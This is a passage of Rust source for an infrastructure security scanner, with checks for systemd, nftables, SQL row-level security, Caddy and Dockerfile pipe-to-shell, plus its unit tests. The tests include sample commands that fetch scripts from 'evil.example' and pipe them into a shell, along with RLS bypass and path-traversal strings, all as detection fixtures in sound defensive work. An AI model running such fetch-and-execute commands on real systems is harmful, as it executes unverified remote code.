        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.starts_with('[') && lower.ends_with(']') {
            in_service = lower == "[service]";
            if in_service {
                has_service_section = true;
                service_line = idx + 1;
            }
            continue;
        }
        if in_service
            && let Some((k, v)) = lower.split_once('=')
            && k.trim() == "nonewprivileges"
        {
            match v.trim() {
                "yes" | "true" | "1" | "on" => has_no_new_privs = true,
                "no" | "false" | "0" | "off" => has_no_new_privs = false,
                _ => {}
            }
        }
    }

    if has_service_section && !has_no_new_privs {
        findings.push(Finding {
            rule_code: "sec:infra_config".to_owned(),
            pattern_key: "infra_config".to_owned(),
            severity: Severity::Warn,
            path: path.to_owned(),
            line: service_line,
            title: "systemd unit missing NoNewPrivileges=yes".to_owned(),
            detail: "Adding `NoNewPrivileges=yes` under `[Service]` blocks setuid/capability privilege escalation.".to_owned(),
        });
    }
    findings
}

fn scan_nftables(path: &str, content: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let mut depth = 0usize;
    let mut in_chain_depth: Option<usize> = None;
    let mut chain_input_accept_line: Option<usize> = None;
    let mut chain_has_drop_or_reject = false;

    for (idx, raw) in content.lines().enumerate() {
        let line_no = idx + 1;
        let lower = raw
            .split('#')
            .next()
            .unwrap_or(raw)
            .trim()
            .to_ascii_lowercase();
        if lower.is_empty() {
            continue;
        }
        let opens = lower.bytes().filter(|&b| b == b'{').count();
        let closes = lower.bytes().filter(|&b| b == b'}').count();

        if in_chain_depth.is_none() && lower.starts_with("chain ") && opens > 0 {
            in_chain_depth = Some(depth + 1);
            chain_input_accept_line = None;
            chain_has_drop_or_reject = false;
        }
        depth += opens;

        if in_chain_depth.is_some() {
            if lower.contains("hook input") && lower.contains("policy accept") {
                chain_input_accept_line = Some(line_no);
            }
            if lower
                .split_whitespace()
                .map(|t| t.trim_matches([';', '{', '}']))
                .any(|tok| matches!(tok, "drop" | "reject"))
            {
                chain_has_drop_or_reject = true;
            }
        }

        depth = depth.saturating_sub(closes);
        if let Some(cd) = in_chain_depth
            && depth < cd
        {
            if let Some(l) = chain_input_accept_line
                && !chain_has_drop_or_reject
            {
                findings.push(Finding {
                    rule_code: "sec:infra_config".to_owned(),
                    pattern_key: "infra_config".to_owned(),
                    severity: Severity::Warn,
                    path: path.to_owned(),
                    line: l,
                    title: "Permissive nftables input chain with no drop rules".to_owned(),
                    detail: "Input chain uses `policy accept` without any drop or reject rules."
                        .to_owned(),
                });
            }
            in_chain_depth = None;
            chain_input_accept_line = None;
            chain_has_drop_or_reject = false;
        }
    }
    if let Some(l) = chain_input_accept_line
        && !chain_has_drop_or_reject
    {
        findings.push(Finding {
            rule_code: "sec:infra_config".to_owned(),
            pattern_key: "infra_config".to_owned(),
            severity: Severity::Warn,
            path: path.to_owned(),
            line: l,
            title: "Permissive nftables input chain with no drop rules".to_owned(),
            detail: "Input chain uses `policy accept` without any drop or reject rules.".to_owned(),
        });
    }
    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_unsafe_sql_migration_and_missing_per_table_rls() {
        let bad = "CREATE TABLE foo (id UUID PRIMARY KEY, org_id UUID NOT NULL);\n\
                   CREATE TABLE bar (id UUID PRIMARY KEY, org_id UUID NOT NULL);\n\
                   ALTER TABLE foo ENABLE ROW LEVEL SECURITY;\n\
                   ALTER TABLE bar ADD COLUMN is_default BOOLEAN NOT NULL;\n";
        let hits = scan_content("crates/x/migrations/0009_foo.sql", bad);
        assert!(
            hits.iter().any(|h| h.title.contains("NOT NULL")),
            "{hits:?}"
        );
        assert!(
            hits.iter()
                .any(|h| h.detail.contains("`bar`")
                    && h.detail.contains("ENABLE ROW LEVEL SECURITY")),
            "second org table missing RLS must still be flagged: {hits:?}"
        );
        assert!(
            !hits.iter().any(|h| h.detail.contains("`foo`")),
            "first org table enabled standard RLS: {hits:?}"
        );

        let good_multiline = "CREATE TABLE foo (id UUID PRIMARY KEY, org_id UUID NOT NULL);\n\
                              ALTER TABLE foo ENABLE ROW LEVEL SECURITY;\n\
                              ALTER TABLE foo ADD COLUMN x TEXT NOT NULL\n\
                                  CHECK (x IN ('a', 'b')) DEFAULT 'a';\n\
                              -- UTF-8 comment: café\n\
                              ALTER TABLE foo ADD COLUMN label TEXT NOT NULL DEFAULT 'café';\n";
        let hits = scan_content("crates/x/migrations/0009_foo.sql", good_multiline);
        assert!(hits.is_empty(), "{hits:?}");
    }

    #[test]
    fn custom_migration_dirs_and_rls_helpers_are_opt_in() {
        let sql = "CREATE TABLE foo (id UUID PRIMARY KEY, org_id UUID NOT NULL);\n\
                   CREATE TABLE bar (id UUID PRIMARY KEY, org_id UUID NOT NULL);\n\
                   SELECT enable_tenant_rls('foo');\n";

        // Custom migration directory is ignored by default.
        assert!(scan_content("db/migrations-extra/0001_tenant.sql", sql).is_empty());

        // Without configuring the custom helper, both tables are flagged in `migrations/`.
        let default_hits = scan_content("migrations/0001_tenant.sql", sql);
        assert_eq!(default_hits.len(), 2, "{default_hits:?}");

        // With `InfraScanOptions`, the custom directory is scanned and the custom helper
        // satisfies RLS for `foo` while `bar` is still blocked.
        let opts = InfraScanOptions {
            migration_dirs: vec!["migrations-extra".to_owned()],
            rls_helpers: vec!["enable_tenant_rls".to_owned()],
        };
        let custom_hits =
            scan_content_with_options("db/migrations-extra/0001_tenant.sql", sql, &opts);
        assert_eq!(custom_hits.len(), 1, "{custom_hits:?}");
        assert!(custom_hits[0].detail.contains("`bar`"), "{custom_hits:?}");
        assert!(
            custom_hits[0].detail.contains("ENABLE ROW LEVEL SECURITY"),
            "{custom_hits:?}"
        );
    }

    #[test]
    fn rls_helper_rejects_bypass_attempts_and_supports_multicall_schema_and_parens_config() {
        let opts = InfraScanOptions {
            migration_dirs: Vec::new(),
            rls_helpers: vec!["enable_tenant_rls()".to_owned()],
        };

        // Bypass attempts must NOT mark `users` as RLS-protected.
        for bypass_stmt in [
            "SELECT enable_tenant_rls(), 'users';",
            "SELECT enable_tenant_rls(123) WHERE note = 'users';",
            "SELECT enable_tenant_rls(123, 'users');",
            "SELECT enable_tenant_rls('a' || 'users');",
            "SELECT fake_enable_tenant_rls('users');",
        ] {
            let sql = format!(
                "CREATE TABLE users (id UUID PRIMARY KEY, org_id UUID NOT NULL);\n{bypass_stmt}\n"
            );
            let hits = scan_content_with_options("migrations/0001_bypass.sql", &sql, &opts);
            assert_eq!(
                hits.len(),
                1,
                "bypass should still be blocked for `{bypass_stmt}`: {hits:?}"
            );
            assert!(hits[0].detail.contains("`users`"), "{hits:?}");
        }

        // Valid multi-call, schema-qualified, padded whitespace, extra args, and type casts succeed.
        let valid_sql = "\
CREATE TABLE users (id UUID PRIMARY KEY, org_id UUID NOT NULL);
CREATE TABLE orders (id UUID PRIMARY KEY, org_id UUID NOT NULL);
CREATE TABLE invoices (id UUID PRIMARY KEY, org_id UUID NOT NULL);
CREATE TABLE audit_logs (id UUID PRIMARY KEY, org_id UUID NOT NULL);
SELECT public.enable_tenant_rls('  \"users\"  '), enable_tenant_rls('public.orders', true);
SELECT \"public\".enable_tenant_rls('invoices'::regclass);
";
        let hits = scan_content_with_options("migrations/0002_valid.sql", valid_sql, &opts);
        assert_eq!(hits.len(), 1, "{hits:?}");
        assert!(
            hits[0].detail.contains("`audit_logs`"),
            "only unprotected table should be flagged: {hits:?}"
        );
    }

    #[test]
    fn migration_dirs_normalization_handles_dot_slash_double_slash_and_ignores_traversal() {
        let sql = "CREATE TABLE foo (id UUID PRIMARY KEY, org_id UUID NOT NULL);\n";

        let valid_opts = InfraScanOptions {
            migration_dirs: vec![
                "./migrations-extra".to_owned(),
                "db//custom_sql/".to_owned(),
            ],
            rls_helpers: Vec::new(),
        };
        assert_eq!(
            scan_content_with_options("migrations-extra/0001.sql", sql, &valid_opts).len(),
            1
        );
        assert_eq!(
            scan_content_with_options("svc/migrations-extra/0001.sql", sql, &valid_opts).len(),
            1
        );
        assert_eq!(
            scan_content_with_options("db/custom_sql/0001.sql", sql, &valid_opts).len(),
            1
        );

        let unsafe_opts = InfraScanOptions {
            migration_dirs: vec![
                ".".to_owned(),
                "./".to_owned(),
                "..".to_owned(),
                "...".to_owned(),
                "foo/../bar".to_owned(),
                "///".to_owned(),
            ],
            rls_helpers: Vec::new(),
        };
        for path in [
            "bar/0001.sql",
            "foo/bar/0001.sql",
            "sql/0001.sql",
            "./0001.sql",
        ] {
            assert!(
                scan_content_with_options(path, sql, &unsafe_opts).is_empty(),
                "unsafe migration_dirs entry should be ignored for {path}"
            );
        }
    }

    #[test]
    fn flags_caddy_admin_exposure_and_dockerfile_pipe() {
        let caddy = "{\n  admin :2019\n}\n";
        assert_eq!(scan_content("etc/Caddyfile", caddy).len(), 1);

        let docker =
            "FROM debian:12\nRUN curl -fsSL https://example.com/install.sh \\\n | /bin/bash\n";
        assert_eq!(scan_content("Dockerfile", docker).len(), 1);
    }

    #[test]
    fn dockerfile_allows_sha256sum_verified_downloads_and_blocks_all_shell_pipes() {
        // Real-world sha256sum-verified downloads (e.g. anthropic-quickstarts OpenShell):
        // `| sha256sum -c -` MUST NOT match `| sh`!
        let verified_and = "\
FROM debian:12-slim
RUN curl -fsSL -o /tmp/ant.tar.gz https://example.com/ant.tar.gz \\
 && echo \"${sha}  /tmp/ant.tar.gz\" | sha256sum -c - \\
 && tar -xzf /tmp/ant.tar.gz -C /usr/local/bin ant
";
        assert!(
            scan_content("Dockerfile", verified_and).is_empty(),
            "sha256sum-verified RUN must not trigger: {:?}",
            scan_content("Dockerfile", verified_and)
        );

        let verified_semi = "\
FROM python:3.12-slim
RUN set -eu; \\
    curl -fsSL -o /tmp/os.tgz https://example.com/os.tgz; \\
    printf '%s  /tmp/os.tgz\\n' \"$os_sha\" | sha256sum -c -; \\
    tar -xzf /tmp/os.tgz -C /usr/local/bin openshell
";
        assert!(
            scan_content("ops/Dockerfile", verified_semi).is_empty(),
            "semicolon-separated sha256sum-verified RUN must not trigger"
        );

        // Direct pipe to shasum/sha512sum/tar is NOT shell execution.
        let pipe_to_checksum = "\
FROM debian:12
RUN curl -fsSL https://example.com/release.tgz | sha256sum
RUN wget -qO- https://example.com/release.tgz | shasum -a 256
RUN curl -fsSL https://example.com/release.tgz | tar -xz -C /usr/local/bin
";
        assert!(
            scan_content("Dockerfile", pipe_to_checksum).is_empty(),
            "piping to sha256sum/shasum/tar is not shell execution"
        );

        // Adversarial true positives MUST all still block!
        for bad in [
            "FROM debian:12\nRUN curl -fsSL https://evil.example/install.sh | sh\n",
            "FROM debian:12\nRUN curl -fsSL https://evil.example/install.sh |bash -s -- --yes\n",
            "FROM debian:12\nRUN wget -qO- https://evil.example/i.sh | /usr/bin/env bash\n",
            "FROM debian:12\nRUN curl -fsSL https://evil.example/i.sh | sudo -E bash\n",
            "FROM debian:12\nRUN curl -fsSL https://evil.example/i.sh | tee /tmp/x | /bin/dash\n",
            "FROM debian:12\nRUN bash <(curl -fsSL https://evil.example/i.sh)\n",
            "FROM debian:12\nRUN sh <(wget -qO- https://evil.example/i.sh)\n",
            "FROM debian:12\nRUN eval \"$(curl -fsSL https://evil.example/i.sh)\"\n",
            "FROM debian:12\nRUN --mount=type=cache,target=/tmp curl -fsSL https://evil.example/i.sh | sh\n",
            "FROM debian:12\nRUN [\"sh\", \"-c\", \"curl -fsSL https://evil.example/i.sh | bash\"]\n",
        ] {
            let hits = scan_content("Dockerfile", bad);
            assert_eq!(hits.len(), 1, "expected block for:\n{bad}\ngot: {hits:?}");
            assert_eq!(hits[0].severity, Severity::Block);
        }
    }
}
